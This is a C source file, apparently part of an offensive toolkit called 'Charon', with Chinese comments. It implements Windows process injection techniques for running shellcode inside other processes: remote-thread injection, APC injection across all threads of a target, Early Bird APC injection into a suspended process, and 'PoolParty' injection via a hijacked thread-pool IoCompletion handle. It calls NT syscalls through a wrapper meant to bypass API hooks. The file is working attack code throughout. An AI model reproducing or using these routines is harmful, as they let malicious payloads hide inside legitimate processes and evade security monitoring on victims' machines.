#include "Inject.h"
#include "InjectUtil.h"
#include "Common.h"
#include "Globals.h"
#include "Memory.h"
#include "NativeUtils.h"
#include "Syscalls.h"

bool RemoteThreadInject(HANDLE hProcess, ShellCode* sc) {
    if (!hProcess || !sc || !sc->code || !sc->len) {
        return false;
    }

    bool   ok = false;
    HANDLE hThread = NULL;
    PVOID  remoteAddr = InjectStageRemotePayload(hProcess, sc);
    if (remoteAddr) {
        if (NT_SUCCESS(CHARON_NT(NtCreateThreadEx)(
                &hThread,
                THREAD_ALL_ACCESS,
                NULL,
                hProcess,
                remoteAddr,
                NULL,
                0,
                0,
                0,
                0,
                NULL))) {
            ok = true;
        } else {
            InjectFreeRemoteRegion(hProcess, remoteAddr);
        }
    }

    /* 只关闭本函数新建的线程句柄；hProcess 归调用方所有 */
    if (hThread) {
        CHARON_NT(NtClose)(hThread);
    }
    return ok;
}

bool ApcInject(HANDLE hProcess, ShellCode* sc) {
    if (!hProcess || !sc || !sc->code || !sc->len) {
        return false;
    }

    PVOID remoteAddr = InjectStageRemotePayload(hProcess, sc);
    if (!remoteAddr) {
        return false;
    }

    /* 直接以已打开的进程句柄为起点枚举线程，线程句柄不经过 PID/TID，也不归调用方所有 */
    DWORD queuedCount = 0;
    HANDLE hThread = NULL;
    for (;;) {
        HANDLE   nextThread = NULL;
        NTSTATUS status = CHARON_NT(NtGetNextThread)(
            hProcess,
            hThread,
            THREAD_SET_CONTEXT,
            0,
            0,
            &nextThread);
        if (!NT_SUCCESS(status) || !nextThread) {
            break;
        }
        if (hThread) {
            CHARON_NT(NtClose)(hThread);
        }
        hThread = nextThread;

        /* 注意：向所有线程投递 APC，若多个线程进入 alertable 等待，负载可能被执行多次 */
        if (NT_SUCCESS(CHARON_NT(NtQueueApcThread)(
                hThread,
                (PKNORMAL_ROUTINE)remoteAddr,
                NULL,
                NULL,
                NULL))) {
            queuedCount++;
        }
    }
    if (hThread) {
        CHARON_NT(NtClose)(hThread);
    }

    if (queuedCount == 0) {
        InjectFreeRemoteRegion(hProcess, remoteAddr);
    }

    return queuedCount > 0;
}

bool EarlyBirdApcInject(LPCWSTR targetPath, LPCWSTR commandLine, ShellCode* sc, PROCESS_INFORMATION* piOut) {
    if (!targetPath || targetPath[0] == L'\0' || !sc || !sc->code || !sc->len || !piOut) {
        return false;
    }

    *piOut = (PROCESS_INFORMATION){ 0 };

    /* CreateProcessW 可能改写命令行缓冲区，这里复制到栈上可变副本 */
    WCHAR  cmdBuffer[CHARON_INJECT_CMDLINE_CHARS];
    LPWSTR cmdLineArg = NULL;
    if (commandLine) {
        SIZE_T len = 0;
        while (commandLine[len] != L'\0') {
            if (len + 1 >= CHARON_INJECT_CMDLINE_CHARS) {
                return false;
            }
            cmdBuffer[len] = commandLine[len];
            len++;
        }
        cmdBuffer[len] = L'\0';
        cmdLineArg = cmdBuffer;
    }

    STARTUPINFOW        si = { 0 };
    PROCESS_INFORMATION pi = { 0 };
    si.cb = sizeof(STARTUPINFOW);

    if (!API.CreateProcessW(
            targetPath,
            cmdLineArg,
            NULL,
            NULL,
            FALSE,
            CREATE_SUSPENDED,
            NULL,
            NULL,
            &si,
            &pi)) {
        return false;
    }

    bool  ok = false;
    PVOID remoteAddr = InjectStageRemotePayload(pi.hProcess, sc);
    if (remoteAddr) {
        if (NT_SUCCESS(CHARON_NT(NtQueueApcThread)(
                pi.hThread,
                (PKNORMAL_ROUTINE)remoteAddr,
                NULL,
                NULL,
                NULL))) {
            if (NT_SUCCESS(CHARON_NT(NtResumeThread)(pi.hThread, NULL))) {
                ok = true;
            }
        }
    }

    if (ok) {
        *piOut = pi;
        return true;
    }

    InjectFreeRemoteRegion(pi.hProcess, remoteAddr);
    CHARON_NT(NtTerminateProcess)(pi.hProcess, 1);

    if (pi.hThread) {
        CHARON_NT(NtClose)(pi.hThread);
    }
    if (pi.hProcess) {
        CHARON_NT(NtClose)(pi.hProcess);
    }

    return false;
}

/** @brief 查询句柄的对象类型是否为 IoCompletion */
static bool QueryHandleIsIoCompletion(HANDLE hObject) {
    if (!hObject) {
        return false;
    }

    BYTE     objBuf[1024];
    ULONG    retLen = 0;
    NTSTATUS status = CHARON_NT(NtQueryObject)(
        hObject,
        ObjectTypeInformation,
        objBuf,
        sizeof(objBuf),
        &retLen);
    if (!NT_SUCCESS(status)) {
        return false;
    }

    POBJECT_TYPE_INFORMATION typeInfo = (POBJECT_TYPE_INFORMATION)objBuf;
    const UNICODE_STRING*    name = &typeInfo->TypeName;
    if (!name->Buffer || name->Length == 0 || (name->Length % sizeof(WCHAR)) != 0) {
        return false;
    }
    return CmpStrAndUniIgnCaseN("IoCompletion", name->Buffer, name->Length / sizeof(WCHAR));
}

/**
 * @brief 从目标进程句柄表复制一个带修改权限、可向线程池投递完成包的 IoCompletion 句柄
 *
 * @details 目标句柄值只在目标进程内有效，因此对每个候选先用 NtDuplicateObject 复制到当前
 *          进程，再用 NtQueryObject 读取副本的对象类型。返回的句柄归调用方所有，需用 NtClose
 *          关闭。仅考虑 GrantedAccess 含 IO_COMPLETION_MODIFY_STATE 的 IoCompletion。
 *
 * @param[in]   hProcess        目标进程句柄（需要 PROCESS_QUERY_INFORMATION | PROCESS_DUP_HANDLE）
 * @param[out]  outIoCompletion 成功时接收当前进程内可用的 IoCompletion 句柄副本
 *
 * @return bool  找到并成功复制返回 true，否则返回 false
 */
static bool AcquireRemoteIoCompletion(HANDLE hProcess, HANDLE* outIoCompletion) {
    if (!hProcess || !outIoCompletion) {
        return false;
    }
    *outIoCompletion = NULL;

    ULONG bufSize = 0;
    PBYTE rawBuf = InjectQueryProcessHandleSnapshot(hProcess, &bufSize);
    if (!rawBuf) {
        return false;
    }
    if (bufSize < offsetof(PROCESS_HANDLE_SNAPSHOT_INFORMATION, Handles)) {
        MemFree((PVOID*)&rawBuf);
        return false;
    }

    PPROCESS_HANDLE_SNAPSHOT_INFORMATION snap = (PPROCESS_HANDLE_SNAPSHOT_INFORMATION)rawBuf;
    ULONG_PTR maxPossible = (bufSize - offsetof(PROCESS_HANDLE_SNAPSHOT_INFORMATION, Handles)) /
                            sizeof(PROCESS_HANDLE_TABLE_ENTRY_INFO);
    ULONG_PTR count = (snap->NumberOfHandles <= maxPossible) ? snap->NumberOfHandles : maxPossible;

    /* ObjectTypeIndex 在整个对象管理器中标识类型，可缓存本次目标快照的类型查询结果 */
    BYTE typeCache[CHARON_TYPE_CACHE_SLOTS] = { 0 };
    bool found = false;

    for (ULONG_PTR i = 0; i < count && !found; i++) {
        const PROCESS_HANDLE_TABLE_ENTRY_INFO* entry = &snap->Handles[i];
        if (!entry->HandleValue) {
            continue;
        }

        ULONG typeIdx = entry->ObjectTypeIndex;
        BYTE  cached = (typeIdx < CHARON_TYPE_CACHE_SLOTS) ? typeCache[typeIdx] : 0;
        /* 0=未分类，1=非 IoCompletion，2=IoCompletion */
        if (cached == 1) {
            continue;
        }

        bool hasModifyAccess = (entry->GrantedAccess & IO_COMPLETION_MODIFY_STATE) != 0;
        if (cached == 2 && !hasModifyAccess) {
            continue;
        }

        HANDLE   duplicate = NULL;
        NTSTATUS dupStatus = CHARON_NT(NtDuplicateObject)(
            hProcess,
            entry->HandleValue,
            NtCurrentProcess(),
            &duplicate,
            0,
            0,
            DUPLICATE_SAME_ACCESS);
        if (!NT_SUCCESS(dupStatus) || !duplicate) {
            continue;
        }

        if (cached == 0) {
            bool isIoCompletion = QueryHandleIsIoCompletion(duplicate);
            if (typeIdx < CHARON_TYPE_CACHE_SLOTS) {
                typeCache[typeIdx] = isIoCompletion ? 2 : 1;
            }
            if (!isIoCompletion) {
                CHARON_NT(NtClose)(duplicate);
                continue;
            }
        }

        if (hasModifyAccess) {
            *outIoCompletion = duplicate;
            found = true;
        } else {
            CHARON_NT(NtClose)(duplicate);
        }
    }

    MemFree((PVOID*)&rawBuf);
    return found;
}

bool PoolPartyTpDirectInject(HANDLE hProcess, ShellCode* sc) {
    if (!hProcess || !sc || !sc->code || !sc->len) {
        return false;
    }

    HANDLE hIoCompletion = NULL;
    if (!AcquireRemoteIoCompletion(hProcess, &hIoCompletion)) {
        return false;
    }

    bool  ok = false;
    PVOID remoteCode = InjectStageRemotePayload(hProcess, sc);
    PVOID remoteDirect = NULL;
    if (remoteCode) {
        SIZE_T directSize = sizeof(TP_DIRECT);
        if (NT_SUCCESS(CHARON_NT(NtAllocateVirtualMemory)(
                hProcess,
                &remoteDirect,
                0,
                &directSize,
                MEM_COMMIT | MEM_RESERVE,
                PAGE_READWRITE)) && remoteDirect) {
            TP_DIRECT direct;
            InjectZeroMemory(&direct, sizeof(direct));
            direct.Callback = remoteCode;

            if (NT_SUCCESS(CHARON_NT(NtWriteVirtualMemory)(hProcess, remoteDirect, &direct, sizeof(direct), NULL)) &&
                NT_SUCCESS(CHARON_NT(NtSetIoCompletion)(hIoCompletion, remoteDirect, remoteDirect, 0, 0))) {
                /* 目标 Worker 会异步读取该 TP_DIRECT 并跳转 Callback；成功时两者都留在目标内 */
                ok = true;
            }
            if (!ok) {
                InjectFreeRemoteRegion(hProcess, remoteDirect);
            }
        }
        if (!ok) {
            InjectFreeRemoteRegion(hProcess, remoteCode);
        }
    }

    CHARON_NT(NtClose)(hIoCompletion);
    return ok;
}
